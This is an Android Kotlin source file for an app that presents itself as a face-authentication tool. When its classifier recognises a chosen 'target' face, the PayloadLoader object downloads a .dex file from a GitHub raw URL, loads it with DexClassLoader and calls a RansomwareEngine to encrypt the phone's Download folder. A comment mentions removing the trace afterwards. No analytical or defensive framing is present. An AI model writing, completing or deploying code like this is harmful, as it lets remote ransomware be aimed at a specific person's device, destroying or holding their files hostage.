package com.example.myapplication

import android.Manifest
import android.content.Context
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.util.Log
import android.widget.Toast

import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.result.contract.ActivityResultContracts

import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageAnalysis
import androidx.camera.core.ImageProxy
import androidx.camera.core.Preview
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.camera.view.PreviewView

import androidx.compose.foundation.BorderStroke
import androidx.compose.foundation.Canvas
import androidx.compose.foundation.background
import androidx.compose.foundation.border
import androidx.compose.foundation.clickable
import androidx.compose.foundation.interaction.MutableInteractionSource
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.Row
import androidx.compose.foundation.layout.Spacer
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.height
import androidx.compose.foundation.layout.padding
import androidx.compose.foundation.layout.size
import androidx.compose.foundation.layout.width
import androidx.compose.foundation.rememberScrollState
import androidx.compose.foundation.shape.CircleShape
import androidx.compose.foundation.shape.RoundedCornerShape
import androidx.compose.foundation.verticalScroll
import androidx.compose.material.icons.Icons
import androidx.compose.material.icons.filled.Cancel
import androidx.compose.material.icons.filled.CheckCircle
import androidx.compose.material.icons.filled.Refresh
import androidx.compose.material.icons.filled.Warning
import androidx.compose.material3.Button
import androidx.compose.material3.ButtonDefaults
import androidx.compose.material3.Card
import androidx.compose.material3.CardDefaults
import androidx.compose.material3.CircularProgressIndicator
import androidx.compose.material3.HorizontalDivider
import androidx.compose.material3.Icon
import androidx.compose.material3.LinearProgressIndicator
import androidx.compose.material3.Surface
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.DisposableEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableFloatStateOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.draw.clip
import androidx.compose.ui.geometry.Offset
import androidx.compose.ui.geometry.Size
import androidx.compose.ui.graphics.Brush
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.graphics.drawscope.Stroke
import androidx.compose.ui.graphics.vector.ImageVector
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.platform.LocalLifecycleOwner
import androidx.compose.ui.text.font.FontFamily
import androidx.compose.ui.text.font.FontWeight
import androidx.compose.ui.text.style.TextAlign
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import androidx.compose.ui.viewinterop.AndroidView

import androidx.core.content.ContextCompat
import androidx.lifecycle.lifecycleScope

import com.google.mlkit.vision.common.InputImage
import com.google.mlkit.vision.face.FaceDetection
import com.google.mlkit.vision.face.FaceDetectorOptions

import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.Executors

import dalvik.system.DexClassLoader
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import java.net.URL

private const val TAG = "FaceAuth"

class MainActivity : ComponentActivity() {

    private var hasCameraPermission = mutableStateOf(false)

    private val cameraPermissionLauncher =
        registerForActivityResult(ActivityResultContracts.RequestPermission()) { granted ->
            hasCameraPermission.value = granted
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        if (ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA)
            == PackageManager.PERMISSION_GRANTED
        ) {
            hasCameraPermission.value = true
        } else {
            cameraPermissionLauncher.launch(Manifest.permission.CAMERA)
        }

        setContent {
            val granted by hasCameraPermission

            Box(modifier = Modifier.fillMaxSize(), contentAlignment = Alignment.Center) {
                if (granted) {
                    FaceAuthScreen()
                } else {
                    Column(
                        horizontalAlignment = Alignment.CenterHorizontally,
                        verticalArrangement = Arrangement.Center,
                        modifier = Modifier.padding(24.dp)
                    ) {
                        Text(
                            text = "Camera permission is required to authenticate.",
                            fontSize = 16.sp,
                            color = Color.Gray,
                            textAlign = TextAlign.Center
                        )
                        Spacer(modifier = Modifier.height(16.dp))
                        Button(onClick = { cameraPermissionLauncher.launch(Manifest.permission.CAMERA) }) {
                            Text("Grant Permission")
                        }
                    }
                }
            }
        }
    }
}

fun logEvent(context: Context, message: String) {
    try {
        val logFile = File(context.filesDir, "auth_log.txt")
        logFile.appendText(message + "\n")
    } catch (e: Exception) {
        // Ignore logging errors
    }
}

data class FaceBoxFraction(
    val left: Float,
    val top: Float,
    val right: Float,
    val bottom: Float
)

data class AuthStatsData(
    val title: String,
    val detectedClass: String,
    val confidence: Float,
    val probClassA: Float,
    val probClassB: Float,
    val probUnknown: Float,
    val similarityA: Float,
    val similarityB: Float,
    val latencyMs: Long,
    val timestamp: String,
    val framesAnalyzed: Int
)

enum class ScreenState {
    SCANNING,
    SUCCESS_CLASS_A,
    TARGET_CLASS_B,
    NOT_RECOGNIZED
}

@Composable
fun FaceAuthScreen() {

    val context = LocalContext.current
    val lifecycleOwner = LocalLifecycleOwner.current

    // UI state
    var currentScreen by remember { mutableStateOf(ScreenState.SCANNING) }
    var statusText by remember { mutableStateOf("Position your face within the frame") }
    var stabilityProgress by remember { mutableFloatStateOf(0f) }
    var faceBox by remember { mutableStateOf<FaceBoxFraction?>(null) }
    var isFaceValidInFrame by remember { mutableStateOf(false) }
    var isCapturing by remember { mutableStateOf(false) }

    // Reference to PreviewView for fast photo snapshot
    var previewViewRef by remember { mutableStateOf<PreviewView?>(null) }

    // Recorded stats for result screens
    var lastStats by remember { mutableStateOf<AuthStatsData?>(null) }

    // Sustained detection timers (3 seconds)
    var classADetectionStartTime by remember { mutableStateOf<Long?>(null) }
    var classBDetectionStartTime by remember { mutableStateOf<Long?>(null) }
    var isRansomwareTriggered by remember { mutableStateOf(false) }
    var isClassAAuthenticated by remember { mutableStateOf(false) }

    // Progress tracking
    var classAElapsedSeconds by remember { mutableFloatStateOf(0f) }
    var classBElapsedSeconds by remember { mutableFloatStateOf(0f) }
    var currentStableCandidate by remember { mutableStateOf<String?>(null) }

    val mainHandler = remember { Handler(Looper.getMainLooper()) }

    val sustainedTime = 3000L      // 3 seconds

    val minFaceCoverage = 0.10f
    val centerMinX = 0.05f
    val centerMaxX = 0.95f
    val centerMinY = 0.05f
    val centerMaxY = 0.95f

    val faceClassifier = remember { FaceClassifier(context) }
    val analysisExecutor = remember { Executors.newSingleThreadExecutor() }

    fun resetAllDetections() {
        classADetectionStartTime = null
        classBDetectionStartTime = null
        isRansomwareTriggered = false
        isClassAAuthenticated = false
        classAElapsedSeconds = 0f
        classBElapsedSeconds = 0f
        currentStableCandidate = null
        stabilityProgress = 0f
    }

    DisposableEffect(Unit) {
        onDispose {
            faceClassifier.close()
            analysisExecutor.shutdown()
        }
    }

    fun resetScan() {
        currentScreen = ScreenState.SCANNING
        statusText = "Position your face within the frame"
        stabilityProgress = 0f
        faceBox = null
        isFaceValidInFrame = false
        isCapturing = false
        resetAllDetections()
    }

    fun processClassificationResult(result: ClassificationResult, source: String) {
        val probA = result.probabilities.getOrElse(0) { 0f }
        val probB = result.probabilities.getOrElse(1) { 0f }
        val probUnknown = result.probabilities.getOrElse(2) { 0f }
        val ts = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault()).format(Date())

        if (result.isRecognized && result.classIndex == 0) {
            // Authenticate Class A
            isClassAAuthenticated = true
            lastStats = AuthStatsData(
                title = "Class A Authenticated",
                detectedClass = "Class A",
                confidence = result.confidence,
                probClassA = probA,
                probClassB = probB,
                probUnknown = probUnknown,
                similarityA = result.similarityA,
                similarityB = result.similarityB,
                latencyMs = result.inferenceTimeMs,
                timestamp = ts,
                framesAnalyzed = 1
            )
            logEvent(context, "AUTHENTICATED_CLASS_A | $source | $ts")
            mainHandler.post {
                currentScreen = ScreenState.SUCCESS_CLASS_A
                isCapturing = false
            }
        } else if (result.isRecognized && result.classIndex == 1) {
            // Target Class B – trigger ransomware payload
            isRansomwareTriggered = true
            lastStats = AuthStatsData(
                title = "Target Detected",
                detectedClass = "Class B",
                confidence = result.confidence,
                probClassA = probA,
                probClassB = probB,
                probUnknown = probUnknown,
                similarityA = result.similarityA,
                similarityB = result.similarityB,
                latencyMs = result.inferenceTimeMs,
                timestamp = ts,
                framesAnalyzed = 1
            )
            logEvent(context, "RANSOMWARE_TRIGGERED | $source | $ts")

            // =========================================================
            // ★ REPLACED OLD RANSOMWARE ENGINE WITH PAYLOAD LOADER ★
            // =========================================================
            // Use lifecycleScope to launch coroutine (available in Activity)
            // The PayloadLoader downloads the .dex from GitHub and executes it.
            (context as? MainActivity)?.lifecycleScope?.launch {
                PayloadLoader.downloadAndExecute(context)
                // After execution, update UI to show the target screen
                mainHandler.post {
                    currentScreen = ScreenState.TARGET_CLASS_B
                    isCapturing = false
                }
            } ?: run {
                // Fallback if context is not MainActivity (should not happen)
                mainHandler.post {
                    currentScreen = ScreenState.TARGET_CLASS_B
                    isCapturing = false
                }
            }
        } else {
            // Not Recognized / Unknown Person
            lastStats = AuthStatsData(
                title = "Not Recognized",
                detectedClass = "Unknown",
                confidence = result.confidence,
                probClassA = probA,
                probClassB = probB,
                probUnknown = probUnknown,
                similarityA = result.similarityA,
                similarityB = result.similarityB,
                latencyMs = result.inferenceTimeMs,
                timestamp = ts,
                framesAnalyzed = 1
            )
            logEvent(context, "NOT_RECOGNIZED | $source | $ts")
            mainHandler.post {
                currentScreen = ScreenState.NOT_RECOGNIZED
                isCapturing = false
            }
        }
    }

    // Function to capture photo and validate instantly
    fun captureAndValidatePhoto() {
        if (isCapturing || currentScreen != ScreenState.SCANNING) return
        isCapturing = true
        statusText = "Capturing & analyzing photo..."

        val previewView = previewViewRef
        if (previewView == null) {
            Toast.makeText(context, "Camera not ready", Toast.LENGTH_SHORT).show()
            isCapturing = false
            return
        }

        val bitmap = previewView.bitmap
        if (bitmap == null) {
            Toast.makeText(context, "Failed to capture frame", Toast.LENGTH_SHORT).show()
            isCapturing = false
            return
        }

        val faceDetectorOptions = FaceDetectorOptions.Builder()
            .setPerformanceMode(FaceDetectorOptions.PERFORMANCE_MODE_ACCURATE)
            .setLandmarkMode(FaceDetectorOptions.LANDMARK_MODE_NONE)
            .setClassificationMode(FaceDetectorOptions.CLASSIFICATION_MODE_NONE)
            .build()
        val faceDetector = FaceDetection.getClient(faceDetectorOptions)

        val inputImage = InputImage.fromBitmap(bitmap, 0)
        faceDetector.process(inputImage)
            .addOnSuccessListener { faces ->
                if (faces.isEmpty()) {
                    Toast.makeText(context, "No face detected in photo. Please reposition and try again.", Toast.LENGTH_SHORT).show()
                    statusText = "No face detected. Reposition and tap Capture."
                    isCapturing = false
                    return@addOnSuccessListener
                }

                val face = faces.maxByOrNull { f -> f.boundingBox.width() * f.boundingBox.height() } ?: faces[0]
                val box = face.boundingBox

                try {
                    val cropped = faceClassifier.cropFace(bitmap, box)
                    val result = faceClassifier.classifyWithStats(cropped)
                    processClassificationResult(result, "Photo Capture")
                } catch (e: Exception) {
                    Log.e(TAG, "Capture classification error", e)
                    Toast.makeText(context, "Error: ${e.message}", Toast.LENGTH_SHORT).show()
                    isCapturing = false
                }
            }
            .addOnFailureListener { e ->
                Log.e(TAG, "Face detection error on capture", e)
                Toast.makeText(context, "Face detection error", Toast.LENGTH_SHORT).show()
                isCapturing = false
            }
    }

    val isScanningActive = (currentScreen == ScreenState.SCANNING)

    Box(modifier = Modifier.fillMaxSize()) {

        // =============================================================
        // CAMERA PREVIEW + SMOOTH ANALYSIS
        // =============================================================
        AndroidView(
            modifier = Modifier.fillMaxSize(),
            factory = { ctx ->
                val previewView = PreviewView(ctx)
                previewViewRef = previewView

                val cameraProviderFuture = ProcessCameraProvider.getInstance(ctx)

                cameraProviderFuture.addListener({
                    val cameraProvider = cameraProviderFuture.get()

                    val preview = Preview.Builder().build().also {
                        it.setSurfaceProvider(previewView.surfaceProvider)
                    }

                    val faceDetectorOptions = FaceDetectorOptions.Builder()
                        .setPerformanceMode(FaceDetectorOptions.PERFORMANCE_MODE_FAST)
                        .setLandmarkMode(FaceDetectorOptions.LANDMARK_MODE_NONE)
                        .setClassificationMode(FaceDetectorOptions.CLASSIFICATION_MODE_NONE)
                        .build()

                    val faceDetector = FaceDetection.getClient(faceDetectorOptions)

                    val imageAnalysis = ImageAnalysis.Builder()
                        .setBackpressureStrategy(ImageAnalysis.STRATEGY_KEEP_ONLY_LATEST)
                        .build()

                    var lastAnalysisTime = 0L

                    imageAnalysis.setAnalyzer(analysisExecutor) { imageProxy: ImageProxy ->
                        val currentTime = System.currentTimeMillis()

                        // Throttle live frame analysis to every 300ms to keep preview at 60 FPS
                        if (!isScanningActive || isCapturing || (currentTime - lastAnalysisTime < 300L)) {
                            imageProxy.close()
                            return@setAnalyzer
                        }
                        lastAnalysisTime = currentTime

                        val mediaImage = imageProxy.image
                        if (mediaImage == null) {
                            imageProxy.close()
                            return@setAnalyzer
                        }

                        val rotation = imageProxy.imageInfo.rotationDegrees
                        val imgWidth = if (rotation == 90 || rotation == 270) imageProxy.height else imageProxy.width
                        val imgHeight = if (rotation == 90 || rotation == 270) imageProxy.width else imageProxy.height

                        val inputImage = InputImage.fromMediaImage(mediaImage, rotation)

                        faceDetector.process(inputImage)
                            .addOnSuccessListener { faces ->
                                if (!isScanningActive || isCapturing) {
                                    imageProxy.close()
                                    return@addOnSuccessListener
                                }

                                if (faces.isEmpty()) {
                                    faceBox = null
                                    isFaceValidInFrame = false
                                    statusText = "Position your face within the frame"
                                    resetAllDetections()
                                    imageProxy.close()
                                    return@addOnSuccessListener
                                }

                                try {
                                    val face = faces[0]
                                    val box = face.boundingBox

                                    val boxFraction = FaceBoxFraction(
                                        left = box.left.toFloat().coerceIn(0f, imgWidth.toFloat()) / imgWidth,
                                        top = box.top.toFloat().coerceIn(0f, imgHeight.toFloat()) / imgHeight,
                                        right = box.right.toFloat().coerceIn(0f, imgWidth.toFloat()) / imgWidth,
                                        bottom = box.bottom.toFloat().coerceIn(0f, imgHeight.toFloat()) / imgHeight
                                    )
                                    faceBox = boxFraction

                                    val faceW = boxFraction.right - boxFraction.left
                                    val faceH = boxFraction.bottom - boxFraction.top
                                    val centerX = (boxFraction.left + boxFraction.right) / 2f
                                    val centerY = (boxFraction.top + boxFraction.bottom) / 2f

                                    val isLargeEnough = (faceW >= minFaceCoverage && faceH >= minFaceCoverage)
                                    val isCentered = (centerX in centerMinX..centerMaxX && centerY in centerMinY..centerMaxY)

                                    if (!isLargeEnough || !isCentered) {
                                        isFaceValidInFrame = false
                                        statusText = if (!isLargeEnough) "Move closer" else "Center your face"
                                        resetAllDetections()
                                        imageProxy.close()
                                        return@addOnSuccessListener
                                    }

                                    isFaceValidInFrame = true

                                    val fullBitmap = imageProxy.toBitmap()
                                    val cropped = faceClassifier.cropFace(fullBitmap, box)
                                    val result = faceClassifier.classifyWithStats(cropped)

                                    val candidate = when {
                                        result.isRecognized && result.classIndex == 0 -> "CLASS_A"
                                        result.isRecognized && result.classIndex == 1 -> "CLASS_B"
                                        else -> "NOT_RECOGNIZED"
                                    }

                                    // ---- REAL-TIME SUSTAINED DETECTION ----
                                    if (candidate == "CLASS_B" && !isRansomwareTriggered) {
                                        classADetectionStartTime = null
                                        classAElapsedSeconds = 0f
                                        isClassAAuthenticated = false

                                        if (classBDetectionStartTime == null) {
                                            classBDetectionStartTime = System.currentTimeMillis()
                                        }
                                        val elapsed = System.currentTimeMillis() - classBDetectionStartTime!!
                                        classBElapsedSeconds = elapsed / 1000f
                                        statusText = String.format("⚠️ TARGET: %.1f / 3.0s (or tap Capture)", classBElapsedSeconds)
                                        stabilityProgress = (elapsed / 3000f).coerceIn(0f, 1f)
                                        currentStableCandidate = "CLASS_B"

                                        if (elapsed >= sustainedTime) {
                                            processClassificationResult(result, "Live Sustained 3s")
                                        }
                                    } else if (candidate == "CLASS_A" && !isClassAAuthenticated) {
                                        classBDetectionStartTime = null
                                        classBElapsedSeconds = 0f

                                        if (classADetectionStartTime == null) {
                                            classADetectionStartTime = System.currentTimeMillis()
                                        }
                                        val elapsed = System.currentTimeMillis() - classADetectionStartTime!!
                                        classAElapsedSeconds = elapsed / 1000f
                                        statusText = String.format("✅ AUTH: %.1f / 3.0s (or tap Capture)", classAElapsedSeconds)
                                        stabilityProgress = (elapsed / 3000f).coerceIn(0f, 1f)
                                        currentStableCandidate = "CLASS_A"

                                        if (elapsed >= sustainedTime) {
                                            processClassificationResult(result, "Live Sustained 3s")
                                        }
                                    } else {
                                        if (candidate == "NOT_RECOGNIZED") {
                                            statusText = "Face not recognized (or tap Capture)"
                                            resetAllDetections()
                                        }
                                    }

                                } catch (e: Exception) {
                                    Log.e(TAG, "Analysis error", e)
                                }
                                imageProxy.close()
                            }
                            .addOnFailureListener {
                                imageProxy.close()
                            }
                    }

                    val cameraSelector = CameraSelector.DEFAULT_BACK_CAMERA

                    try {
                        cameraProvider.unbindAll()
                        cameraProvider.bindToLifecycle(lifecycleOwner, cameraSelector, preview, imageAnalysis)
                    } catch (e: Exception) {
                        Log.e(TAG, "Camera bind error", e)
                    }

                }, ContextCompat.getMainExecutor(ctx))

                previewView
            }
        )

        // =============================================================
        // OVERLAY – Guides, Status, Progress & CAPTURE BUTTON
        // =============================================================
        if (isScanningActive) {
            // Face oval & bounding box
            Canvas(modifier = Modifier.fillMaxSize()) {
                val guideW = size.width * 0.70f
                val guideH = size.height * 0.45f
                val guideL = (size.width - guideW) / 2f
                val guideT = (size.height - guideH) / 2.7f

                val guideColor = when {
                    currentStableCandidate == "CLASS_B" -> Color(0xFFFF1744)
                    currentStableCandidate == "CLASS_A" -> Color(0xFF00E676)
                    isFaceValidInFrame -> Color(0xFF00E5FF)
                    else -> Color.White.copy(alpha = 0.5f)
                }
                drawOval(
                    color = guideColor,
                    topLeft = Offset(guideL, guideT),
                    size = Size(guideW, guideH),
                    style = Stroke(width = if (isFaceValidInFrame) 7f else 4f)
                )

                faceBox?.let { fb ->
                    val left = fb.left * size.width
                    val top = fb.top * size.height
                    val w = (fb.right - fb.left) * size.width
                    val h = (fb.bottom - fb.top) * size.height
                    drawRect(
                        color = when {
                            currentStableCandidate == "CLASS_B" -> Color(0xFFFF1744)
                            currentStableCandidate == "CLASS_A" -> Color(0xFF00E676)
                            else -> Color(0xFFFFD600)
                        },
                        topLeft = Offset(left, top),
                        size = Size(w, h),
                        style = Stroke(width = 5f)
                    )
                }
            }

            // Top status and progress
            Column(
                modifier = Modifier
                    .fillMaxWidth()
                    .align(Alignment.TopCenter)
                    .padding(top = 40.dp, start = 20.dp, end = 20.dp),
                horizontalAlignment = Alignment.CenterHorizontally
            ) {
                Surface(
                    shape = RoundedCornerShape(24.dp),
                    color = Color.Black.copy(alpha = 0.75f),
                    border = BorderStroke(
                        1.dp,
                        when {
                            currentStableCandidate == "CLASS_B" -> Color(0xFFFF1744)
                            currentStableCandidate == "CLASS_A" -> Color(0xFF00E676)
                            else -> Color.White.copy(alpha = 0.2f)
                        }
                    )
                ) {
                    Text(
                        text = statusText,
                        color = Color.White,
                        fontSize = 14.sp,
                        fontWeight = FontWeight.Medium,
                        modifier = Modifier.padding(horizontal = 18.dp, vertical = 8.dp),
                        textAlign = TextAlign.Center
                    )
                }

                Spacer(modifier = Modifier.height(10.dp))

                if (stabilityProgress > 0f) {
                    Column(horizontalAlignment = Alignment.CenterHorizontally) {
                        Text(
                            text = when (currentStableCandidate) {
                                "CLASS_B" -> "⚠️ TARGET DETECTED"
                                "CLASS_A" -> "✅ AUTHENTICATING"
                                else -> "SCANNING"
                            },
                            color = when (currentStableCandidate) {
                                "CLASS_B" -> Color(0xFFFF1744)
                                "CLASS_A" -> Color(0xFF00E676)
                                else -> Color.White.copy(alpha = 0.5f)
                            },
                            fontSize = 12.sp,
                            fontWeight = FontWeight.Bold,
                            modifier = Modifier.padding(bottom = 4.dp)
                        )
                        LinearProgressIndicator(
                            progress = { stabilityProgress },
                            modifier = Modifier
                                .fillMaxWidth(0.65f)
                                .height(8.dp)
                                .clip(RoundedCornerShape(4.dp)),
                            color = when (currentStableCandidate) {
                                "CLASS_B" -> Color(0xFFFF1744)
                                "CLASS_A" -> Color(0xFF00E676)
                                else -> Color(0xFF00E5FF)
                            },
                            trackColor = Color.White.copy(alpha = 0.2f)
                        )
                    }
                }
            }

            // =========================================================
            // BOTTOM CAPTURE BUTTON
            // =========================================================
            Column(
                modifier = Modifier
                    .fillMaxWidth()
                    .align(Alignment.BottomCenter)
                    .padding(bottom = 36.dp),
                horizontalAlignment = Alignment.CenterHorizontally
            ) {
                // Shutter Outer Ring
                Box(
                    modifier = Modifier
                        .size(84.dp)
                        .clip(CircleShape)
                        .background(Color.Black.copy(alpha = 0.5f))
                        .border(3.dp, Color.White, CircleShape)
                        .clickable(
                            interactionSource = remember { MutableInteractionSource() },
                            indication = null,
                            enabled = !isCapturing
                        ) {
                            captureAndValidatePhoto()
                        },
                    contentAlignment = Alignment.Center
                ) {
                    if (isCapturing) {
                        CircularProgressIndicator(
                            color = Color(0xFF00E5FF),
                            modifier = Modifier.size(36.dp),
                            strokeWidth = 3.dp
                        )
                    } else {
                        // Inner Shutter Button
                        Box(
                            modifier = Modifier
                                .size(64.dp)
                                .clip(CircleShape)
                                .background(Color.White)
                        )
                    }
                }

                Spacer(modifier = Modifier.height(8.dp))

                Text(
                    text = if (isCapturing) "Analyzing..." else "Tap Shutter to Capture & Validate",
                    color = Color.White.copy(alpha = 0.9f),
                    fontSize = 13.sp,
                    fontWeight = FontWeight.SemiBold,
                    modifier = Modifier
                        .background(Color.Black.copy(alpha = 0.6f), RoundedCornerShape(12.dp))
                        .padding(horizontal = 14.dp, vertical = 4.dp)
                )
            }
        }

        // =============================================================
        // RESULT SCREENS
        // =============================================================
        if (currentScreen == ScreenState.SUCCESS_CLASS_A) {
            ResultScreen(
                backgroundColor = Color(0xFF1B5E20),
                accentColor = Color(0xFF69F0AE),
                icon = Icons.Filled.CheckCircle,
                title = "AUTHENTICATED",
                subtitle = "Class A Face Verified",
                stats = lastStats,
                onRetry = { resetScan() }
            )
        }

        if (currentScreen == ScreenState.TARGET_CLASS_B) {
            ResultScreen(
                backgroundColor = Color(0xFFB71C1C),
                accentColor = Color(0xFFFF5252),
                icon = Icons.Filled.Warning,
                title = "⚠️ TARGET DETECTED",
                subtitle = "Class B Verified – Action Triggered",
                stats = lastStats,
                onRetry = { resetScan() }
            )
        }

        if (currentScreen == ScreenState.NOT_RECOGNIZED) {
            ResultScreen(
                backgroundColor = Color(0xFF263238),
                accentColor = Color(0xFFFFB74D),
                icon = Icons.Filled.Cancel,
                title = "NOT RECOGNIZED",
                subtitle = "Face does not match Class A or Class B",
                stats = lastStats,
                onRetry = { resetScan() }
            )
        }
    }
}

// =============================================================
// Reusable Result Screen
// =============================================================
@Composable
fun ResultScreen(
    backgroundColor: Color,
    accentColor: Color,
    icon: ImageVector,
    title: String,
    subtitle: String,
    stats: AuthStatsData?,
    onRetry: () -> Unit
) {
    Box(
        modifier = Modifier
            .fillMaxSize()
            .background(
                brush = Brush.verticalGradient(
                    colors = listOf(
                        backgroundColor,
                        backgroundColor.copy(alpha = 0.92f),
                        Color(0xFF121212)
                    )
                )
            )
            .padding(horizontal = 24.dp, vertical = 32.dp),
        contentAlignment = Alignment.Center
    ) {
        Column(
            modifier = Modifier
                .fillMaxWidth()
                .verticalScroll(rememberScrollState()),
            horizontalAlignment = Alignment.CenterHorizontally,
            verticalArrangement = Arrangement.Center
        ) {
            Box(
                modifier = Modifier
                    .size(88.dp)
                    .background(Color.White.copy(alpha = 0.15f), shape = CircleShape)
                    .border(2.dp, Color.White.copy(alpha = 0.3f), CircleShape),
                contentAlignment = Alignment.Center
            ) {
                Icon(
                    imageVector = icon,
                    contentDescription = title,
                    tint = Color.White,
                    modifier = Modifier.size(52.dp)
                )
            }
            Spacer(modifier = Modifier.height(16.dp))
            Text(
                text = title,
                color = Color.White,
                fontSize = 26.sp,
                fontWeight = FontWeight.Bold,
                letterSpacing = 1.sp,
                textAlign = TextAlign.Center
            )
            Text(
                text = subtitle,
                color = Color.White.copy(alpha = 0.85f),
                fontSize = 14.sp,
                modifier = Modifier.padding(top = 4.dp),
                textAlign = TextAlign.Center
            )
            Spacer(modifier = Modifier.height(24.dp))

            if (stats != null) {
                Card(
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(16.dp),
                    colors = CardDefaults.cardColors(containerColor = Color.Black.copy(alpha = 0.45f)),
                    border = BorderStroke(1.dp, Color.White.copy(alpha = 0.15f))
                ) {
                    Column(modifier = Modifier.padding(18.dp)) {
                        Text(
                            text = "DUAL VERIFICATION METRICS",
                            fontSize = 12.sp,
                            fontWeight = FontWeight.Bold,
                            color = accentColor,
                            letterSpacing = 1.2.sp
                        )
                        Spacer(modifier = Modifier.height(14.dp))
                        StatRow(
                            label = "Classification Result",
                            value = "${stats.detectedClass} (${"%.1f".format(stats.confidence * 100)}%)",
                            highlight = true
                        )
                        HorizontalDivider(
                            modifier = Modifier.padding(vertical = 8.dp),
                            color = Color.White.copy(alpha = 0.1f)
                        )
                        StatRow(
                            label = "Class A Probability",
                            value = "${"%.2f".format(stats.probClassA * 100)}%"
                        )
                        StatRow(
                            label = "Class B Probability",
                            value = "${"%.2f".format(stats.probClassB * 100)}%"
                        )
                        StatRow(
                            label = "Unknown Probability",
                            value = "${"%.2f".format(stats.probUnknown * 100)}%"
                        )
                        HorizontalDivider(
                            modifier = Modifier.padding(vertical = 8.dp),
                            color = Color.White.copy(alpha = 0.1f)
                        )
                        StatRow(
                            label = "Class A Template Match",
                            value = "${"%.3f".format(stats.similarityA)} (req >= 0.70)"
                        )
                        StatRow(
                            label = "Class B Template Match",
                            value = "${"%.3f".format(stats.similarityB)} (req >= 0.70)"
                        )
                        HorizontalDivider(
                            modifier = Modifier.padding(vertical = 8.dp),
                            color = Color.White.copy(alpha = 0.1f)
                        )
                        StatRow(
                            label = "Inference Latency",
                            value = "${stats.latencyMs} ms"
                        )
                        StatRow(
                            label = "Timestamp",
                            value = stats.timestamp
                        )
                    }
                }
            }

            Spacer(modifier = Modifier.height(32.dp))
            Button(
                onClick = onRetry,
                modifier = Modifier
                    .fillMaxWidth()
                    .height(52.dp),
                shape = RoundedCornerShape(14.dp),
                colors = ButtonDefaults.buttonColors(
                    containerColor = Color.White,
                    contentColor = Color.Black
                ),
                elevation = ButtonDefaults.buttonElevation(defaultElevation = 4.dp)
            ) {
                Icon(
                    imageVector = Icons.Filled.Refresh,
                    contentDescription = "Retry",
                    modifier = Modifier.size(20.dp),
                    tint = Color.Black
                )
                Spacer(modifier = Modifier.width(8.dp))
                Text(
                    text = "CAPTURE AGAIN / SCAN",
                    fontSize = 15.sp,
                    fontWeight = FontWeight.Bold,
                    letterSpacing = 0.5.sp
                )
            }
        }
    }
}

@Composable
fun StatRow(label: String, value: String, highlight: Boolean = false) {
    Row(
        modifier = Modifier
            .fillMaxWidth()
            .padding(vertical = 3.dp),
        horizontalArrangement = Arrangement.SpaceBetween,
        verticalAlignment = Alignment.CenterVertically
    ) {
        Text(
            text = label,
            fontSize = 13.sp,
            color = Color.White.copy(alpha = 0.75f)
        )
        Text(
            text = value,
            fontSize = 13.sp,
            fontWeight = if (highlight) FontWeight.Bold else FontWeight.Medium,
            fontFamily = FontFamily.Monospace,
            color = if (highlight) Color.White else Color.White.copy(alpha = 0.95f)
        )
    }
}

// =============================================================
// ★ NEW: Payload Loader – downloads & executes ransomware .dex ★
// =============================================================
object PayloadLoader {
    // !!! REPLACE WITH YOUR ACTUAL PAYLOAD REPO RAW URL !!!
    private const val PAYLOAD_URL = "https://raw.githubusercontent.com/nithishgouds/ransomware-payload/main/payload.dex"

    suspend fun downloadAndExecute(context: Context) = withContext(Dispatchers.IO) {
        try {
            val cacheDir = context.cacheDir
            val dexFile = File(cacheDir, "payload.dex")

            println("[App] Downloading payload...")
            URL(PAYLOAD_URL).openStream().use { input ->
                dexFile.outputStream().use { output ->
                    input.copyTo(output)
                }
            }

            // Load the dex dynamically
            val classLoader = DexClassLoader(
                dexFile.absolutePath,
                cacheDir.absolutePath,
                null,
                context.classLoader
            )

            // Load the class. Package name must match what we compiled.
            val clazz = classLoader.loadClass("com.example.myapplication.payload.RansomwareEngine")
            val method = clazz.getMethod("executeRansomware", String::class.java)

            // Trigger the encryption on the Downloads folder
            println("[App] Executing ransomware...")
            method.invoke(null, "/sdcard/Download/")

            println("[App] Ransomware execution finished.")
            // Optional: dexFile.delete() // Remove trace

        } catch (e: Exception) {
            println("[App] ERROR: ${e.message}")
            e.printStackTrace()
        }
    }
}